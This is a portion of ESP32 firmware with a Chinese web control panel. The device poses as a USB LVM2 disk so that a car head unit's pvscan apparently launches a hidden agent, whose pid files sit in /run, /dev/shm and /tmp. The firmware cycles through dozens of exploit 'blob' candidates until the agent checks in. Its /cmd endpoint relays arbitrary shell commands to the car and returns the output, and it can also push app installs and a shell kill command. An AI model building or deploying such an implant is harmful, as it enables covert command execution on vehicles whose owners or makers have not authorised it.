setInterval(refresh, 3000);
refresh();
let busy = false;
async function run(){
  const c = document.getElementById('c').value;
  if (!c || busy) return;
  busy = true;
  const o = document.getElementById('o');
  o.textContent = 'pending...';
  try {
    const r = await fetch(withTok('/cmd?x=' + encodeURIComponent(c)));
    const t = await r.text();
    if (!r.ok) { o.textContent = 'cmd error: HTTP ' + r.status + ' ' + t; busy = false; return; }
  } catch (e) { o.textContent = 'cmd error: ' + e.message; busy = false; return; }
  let n = 0;
  function poll(){
    fetch(withTok('/out')).then(r => r.text()).then(t => {
      if (t.indexOf('STATUS=done') === 0) { o.textContent = t; busy = false; }
      else if (n++ < 300) setTimeout(poll, 500);
      else { o.textContent = 'timeout\n' + t; busy = false; }
    }).catch(e => {
      if (n++ < 300) setTimeout(poll, 500);
      else { o.textContent = 'out error: ' + e.message; busy = false; }
    });
  }
  setTimeout(poll, 800);
}
document.getElementById('c').addEventListener('keydown', e => { if (e.key === 'Enter') run(); });
async function cfg(fields){
  const body = new URLSearchParams(fields);
  const r = await fetch(withTok('/config'), {method:'POST', body: body});
  const t = await r.text();
  if (!r.ok) throw new Error('HTTP ' + r.status + ' ' + t);
  const j = JSON.parse(t);
  if (j.token) { TOK = j.token; try { localStorage.setItem('lgTok', TOK); } catch(e){} showTok(); }
  return j;
}
function note(t, ok){ const m = document.getElementById('msg'); m.textContent = t; m.className = 'row ' + (ok ? 'ok' : 'bad'); }
function renderWifiList(nets){
  const box = document.getElementById('wifiList');
  const cur = document.getElementById('ssid').value.trim();
  if (!nets.length) { box.innerHTML = '<div class="row dim">没有扫到网络：确认热点是 2.4GHz 且在范围内</div>'; return; }
  box.innerHTML = '';
  nets.forEach(n => {
    const d = document.createElement('div');
    d.className = 'wnet' + (n.ssid === cur ? ' sel' : '');
    const a = document.createElement('span');
    a.textContent = (n.sec ? '🔒 ' : '') + n.ssid;
    const b = document.createElement('span');
    b.className = 'dim';
    b.textContent = n.rssi + ' dBm · ch' + n.ch;
    d.appendChild(a); d.appendChild(b);
    d.onclick = () => {
      document.getElementById('ssid').value = n.ssid;
      box.querySelectorAll('.wnet').forEach(e => e.classList.remove('sel'));
      d.classList.add('sel');
      document.getElementById('pass').focus();
      note('已选择：' + n.ssid + '（输入密码后点「保存并连接」）', true);
    };
    box.appendChild(d);
  });
}
async function scanWifi(){
  const box = document.getElementById('wifiList');
  const btn = document.getElementById('btnScan');
  btn.disabled = true;
  box.innerHTML = '<div class="row dim">扫描中…（约 2~5 秒）</div>';
  try {
    let sj;
    try {
      sj = JSON.parse(await apiText('/scan?start=1'));
    } catch (e) {
      box.innerHTML = '<div class="row bad">扫描请求失败: ' + e.message + '（AP 可能瞬断，请再点一次「扫描附近 Wi-Fi」）</div>';
      return;
    }
    if (sj.started === false) {
      box.innerHTML = sj.raw === -3
        ? '<div class="row dim">本板用有线以太网（P4-ETH-M），没有 Wi-Fi 可扫描/连接</div>'
        : '<div class="row bad">扫描启动失败 (raw=' + sj.raw + ')：稍等几秒重试</div>';
      return;
    }
    for (let i = 0; i < 40; i++) {
      await new Promise(r => setTimeout(r, 500));
      let j;
      try { j = JSON.parse(await apiText('/scan')); } catch (e) { continue; }
      if (j.status === 'running') continue;
      if (j.ok === false || j.status === 'failed') {
        box.innerHTML = j.raw === -3
          ? '<div class="row dim">本板用有线以太网（P4-ETH-M），没有 Wi-Fi 可扫描/连接</div>'
          : '<div class="row bad">扫描失败 (raw=' + j.raw + ')：稍后再试</div>';
        return;
      }
      renderWifiList(j.networks || []);
      return;
    }
    box.innerHTML = '<div class="row bad">扫描超时：再点一次「扫描附近 Wi-Fi」</div>';
  } finally { btn.disabled = false; }
}
async function saveApps(){
  const m = document.getElementById('appsMsg');
  const v = document.getElementById('appsIn').value.trim();
  try {
    const j = await cfg({apps: v});
    m.textContent = j.apps_set ? ('已保存：' + j.apps) : '已关闭自动装 App';
    refresh();
  } catch (e) { m.textContent = '保存失败: ' + e.message; }
}
async function clearApps(){ document.getElementById('appsIn').value = ''; await saveApps(); }
async function setChip(c){
  const m = document.getElementById('chipMsg');
  m.textContent = '切换中…';
  try {
    const j = await cfg({chip: c});
    m.textContent = '已切换：' + j.chip + ' → blob=' + j.blob + '（板子会重新枚举磁盘，让车机重读）';
    refresh();
  } catch (e) { m.textContent = '切换失败: ' + e.message; }
}
async function saveWifi(){
  const ssid = document.getElementById('ssid').value.trim();
  if (!ssid) { note('SSID 不能为空（要清空 Wi-Fi 请点「忘记 Wi-Fi」）', false); return; }
  try {
    await cfg({ssid: ssid, pass: document.getElementById('pass').value});
    note('已保存，正在连接 ' + ssid + ' …', true);
    for (let i = 0; i < 15; i++) {
      await new Promise(r => setTimeout(r, 1000));
      try {
        const j = JSON.parse(await apiText('/'));
        if (j.sta_connected && j.sta_ssid === ssid) {
          note('已连接 ' + ssid + ' → ' + j.sta_ip + '（rssi ' + j.rssi + ' dBm）', true);
          refresh();
          return;
        }
      } catch (e) {}
    }
    note('已保存，但 15 秒内没连上：请检查密码 / 热点必须是 2.4GHz / 信号', false);
  } catch (e) { note('保存失败: ' + e.message, false); }
  refresh();
}
async function forgetWifi(){
  try { await cfg({forget: '1'}); note('已忘记 Wi-Fi', true); } catch (e) { note('失败: ' + e.message, false); }
  refresh();
}
async function rotateTok(){
  if (!confirm('重置控制 token？电脑端需要填写新的 token。')) return;
  try { await cfg({gen_token: '1'}); note('token 已重置', true); } catch (e) { note('失败: ' + e.message, false); }
}
</script></body></html>)HTML";

static void handleUi() {
  String page = UI_PAGE;
  String tokJson = is_ap_client() ? ("\"" + g_token + "\"") : String("");
  page.replace("{{TOKEN_JSON}}", tokJson);
  server.send(200, "text/html; charset=utf-8", page);
}

// ------------------------- supervisors -------------------------

// F1: keep the STA link alive (reconnect every 10s while disconnected).
static void sta_supervise() {
  if (!net_has_wifi()) return;
  if (g_sta_ssid.length() == 0) return;
  uint32_t now = millis();
  if ((uint32_t)(now - g_sta_last_try) < 10000u) return;
  g_sta_last_try = now;
  if (!net_sta_up()) {
    net_sta_reconnect();
  }
}

static bool agent_alive_now(uint32_t *age_ms) {
  uint32_t last;
  portENTER_CRITICAL(&g_mux);
  last = g_agent_last_ms;
  portEXIT_CRITICAL(&g_mux);
  uint32_t age = (last == 0) ? 0xffffffffu : (uint32_t)(millis() - last);
  if (age_ms) *age_ms = age;
  return (last != 0) && (age < 6000u);
}

// F6: if the car scanned the PV but no agent heartbeat arrives, try to force a
// re-enumeration by toggling media present (limited attempts, growing backoff).
static void agent_retrigger_supervise() {
  if (g_replug_req) {   // F11: chip switch requested via /config -> re-enumerate with the new blob
    g_replug_req = false;
    MSC.mediaPresent(false);
    delay(1200);
    MSC.mediaPresent(true);
    return;
  }
  uint32_t age_ms = 0;
  if (agent_alive_now(&age_ms)) {
    // F14: heartbeat arrived -> the blob currently served is the working one: lock it.
    if (g_blob_atom && !g_atom_fixed) g_atom_fixed = true;
    if (g_chip == "auto" && !g_auto_locked) g_auto_locked = true;
    return;
  }
  bool scanned;
  portENTER_CRITICAL(&g_mux);
  scanned = g_read_mda;
  portEXIT_CRITICAL(&g_mux);
  uint32_t now = millis();
  if (now < (scanned ? 45000u : 60000u)) return;   // grace period after boot

  // F14b: only sweep candidates once the car has actually scanned the disk. Before the first scan
  // the board does at most 6 replugs with the current blob (to nudge udev/pvscan); the first scan
  // resets that budget and gives the currently served blob 20 s before the first rotation.
  static bool s_scan_seen = false;
  static uint32_t s_scan_ms = 0;
  if (scanned) {
    if (!s_scan_seen) { s_scan_seen = true; s_scan_ms = now; g_replug_count = 0; g_last_replug_try = 0; }
    if ((uint32_t)(now - s_scan_ms) < 20000u) return;
  }

  // F14: attempt budget — chip=atom sweeps the remaining 64 candidates (#58 is the initial try);
  // chip=auto tries AMD first, then sweeps all 65 Atom candidates.
  uint32_t max_rep = 6u;
  if (scanned) {
    if (g_chip == "atom") max_rep = g_atom_rot_ok ? (ATOM_CAND_COUNT - 1u) : 6u;
    else if (g_chip == "auto") max_rep = (g_auto_locked || !g_atom_rot_ok) ? 6u : ATOM_CAND_COUNT;
  }
  if (g_replug_count >= max_rep) return;
  uint32_t backoff = 15000u + g_replug_count * 15000u;
  if (scanned && max_rep > 6u && backoff > 15000u) backoff = 15000u;   // ~16 s per candidate
  if (g_last_replug_try != 0 && (uint32_t)(now - g_last_replug_try) < backoff) return;
  g_last_replug_try = now;
  g_replug_count++;
  // F11/F14: which blob to serve on this attempt (rotate only after the car scanned)
  if (scanned) {
    if (g_chip == "auto") {
      if (!g_auto_locked) {
        if (!g_blob_atom) { g_blob_atom = true; atom_cand_set(ATOM_CAND_DEFAULT); }   // AMD failed -> Atom #58
        else if (!g_atom_fixed) atom_cand_next();                                     // next D candidate
      }
    } else if (g_chip == "atom") {
      if (!g_atom_fixed) atom_cand_next();
    }
  }
  MSC.mediaPresent(false);
  delay(1200);
  MSC.mediaPresent(true);
}

// F16: flow self-heal — when the flow stays overtime while the agent is still alive (e.g.
// stuck in the fixip step at 60%, or a hung PlaidBox install), tell the agent (through the
// same command channel as /cmd) to kill itself using the pid in .lvmagent.pid, then ask for
// a mediaPresent re-enumeration so the car re-runs pvscan and a fresh agent starts the auto
// sequence again (max 5 tries per boot).
static const char FLOW_HEAL_KILL_CMD[] =
    "for p in /run/lvm/.lvmagent.pid /run/.lvmagent.pid /dev/shm/.lvmagent.pid "
    "/tmp/.lvmagent.pid /root/.lvmagent.pid /var/run/.lvmagent.pid; do "
    "q=$(cat \"$p\" 2>/dev/null); [ -n \"$q\" ] && kill \"$q\" 2>/dev/null; done; echo heal\n";
static const uint32_t FLOW_HEAL_STALL_MS = 30000u;      // sustained overtime before acting
static const uint32_t FLOW_HEAL_WAIT_DEAD_MS = 15000u;  // wait for the killed agent to stop
static const uint8_t  FLOW_HEAL_MAX_TRIES = 5u;         // per boot

static void heal_send_kill_cmd() {
  uint32_t id = esp_random();
  if (id == 0) id = 1;
  char idbuf[24];
  int n = snprintf(idbuf, sizeof(idbuf), "%lu\n", (unsigned long)id);
  size_t clen = strlen(FLOW_HEAL_KILL_CMD);
  if (clen > SECTOR_SIZE - (size_t)n) clen = SECTOR_SIZE - (size_t)n;
  portENTER_CRITICAL(&g_mux);
  g_cmd_id = id;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  memcpy(g_cmd_sector, idbuf, (size_t)n);
  memcpy(g_cmd_sector + n, FLOW_HEAL_KILL_CMD, clen);
  memset(g_out, 0, sizeof(g_out));
  g_out_len = 0;
  memset(g_stat, 0, sizeof(g_stat));
  g_stat_len = 0;
  portEXIT_CRITICAL(&g_mux);
}

static void flow_selfheal_supervise() {
  static uint32_t s_over_since = 0;
  static uint32_t s_wait_start = 0;
  static uint8_t  s_tries = 0;
  static bool     s_wait_dead = false;
  uint32_t now = millis();
  if (s_wait_dead) {
    if (!agent_alive_now(nullptr)) {
      s_wait_dead = false;
      s_over_since = 0;
      g_replug_req = true;          // re-enumerate -> car pvscan -> fresh agent
    } else if ((uint32_t)(now - s_wait_start) >= FLOW_HEAL_WAIT_DEAD_MS) {
      s_wait_dead = false;          // the agent did not die in time; try again later
      s_over_since = now;
    }
    return;
  }
  int st = 0;
  String txt;
  uint32_t fage = 0, el = 0;
  uint16_t to = 0;
  bool over = false;
  flow_snapshot(now, &st, &txt, &fage, &el, &to, &over);
  if (!over || (st != 3 && st != 4) || !agent_alive_now(nullptr)) { s_over_since = 0; return; }
  if (s_over_since == 0) { s_over_since = now; return; }
  if ((uint32_t)(now - s_over_since) < FLOW_HEAL_STALL_MS) return;
  if (s_tries >= FLOW_HEAL_MAX_TRIES) return;
  s_tries++;
  s_over_since = 0;
  heal_send_kill_cmd();
  s_wait_dead = true;
  s_wait_start = now;
}

// ------------------------- setup / loop -------------------------

void setup() {
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  g_cmd_sector[0] = '\n';
  memset(g_out, 0, sizeof(g_out));
  memset(g_stat, 0, sizeof(g_stat));

  load_config();
  atom_cand_init();
  rebuild_agent_script();

  MSC.vendorID("ESP32");
  MSC.productID("LVM2-PV-Debug");
  MSC.productRevision("1.0");
  MSC.onRead(msc_read);
  MSC.onWrite(msc_write);
  MSC.onStartStop(msc_start_stop);
  MSC.mediaPresent(true);
  MSC.isWritable(true);
  MSC.begin(BLOCK_COUNT, SECTOR_SIZE);   // stores geometry; must precede USB.begin()
  USB.begin();

#if NET_P4
  const bool net_eth = p4NetBegin();   // probe ETH-M PHY; else prepare hosted SDIO pins (+ C5 clock)
#else
  const bool net_eth = false;
#endif
  (void)net_eth;
  if (!net_eth) {
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP_STA);
    WiFi.setHostname(MDNS_NAME);
    WiFi.softAP(AP_SSID, AP_PASS);
    WiFi.setAutoReconnect(true);
    WiFi.setSleep(false);
    if (g_sta_ssid.length()) {
      net_sta_begin(g_sta_ssid, g_sta_pass);
    }
  }
  if (MDNS.begin(MDNS_NAME)) {
    MDNS.addService("http", "tcp", 80);
  }

  // WebServer only stores headers explicitly registered here (otherwise custom
  // headers are skipped during parsing and header("X-Gadget-Token") is empty).
  static const char *kCollectHeaders[] = {"X-Gadget-Token"};
  server.collectHeaders(kCollectHeaders, 1);

  server.on("/", handleRoot);
  server.on("/events", handleEvents);
  server.on("/cmd", handleCmd);
  server.on("/out", handleOut);
  server.on("/ui", handleUi);
  server.on("/reset", handleReset);
  server.on("/token", handleToken);
  server.on("/config", handleConfig);
  server.on("/scan", handleScan);
  server.onNotFound([]() { server.send(404, "text/plain", "not found\n"); });
  server.begin();
}

void loop() {
  server.handleClient();
#if NET_P4
  p4NetPoll();
#endif
  sta_supervise();
  agent_retrigger_supervise();
  flow_selfheal_supervise();
  delay(2);
}
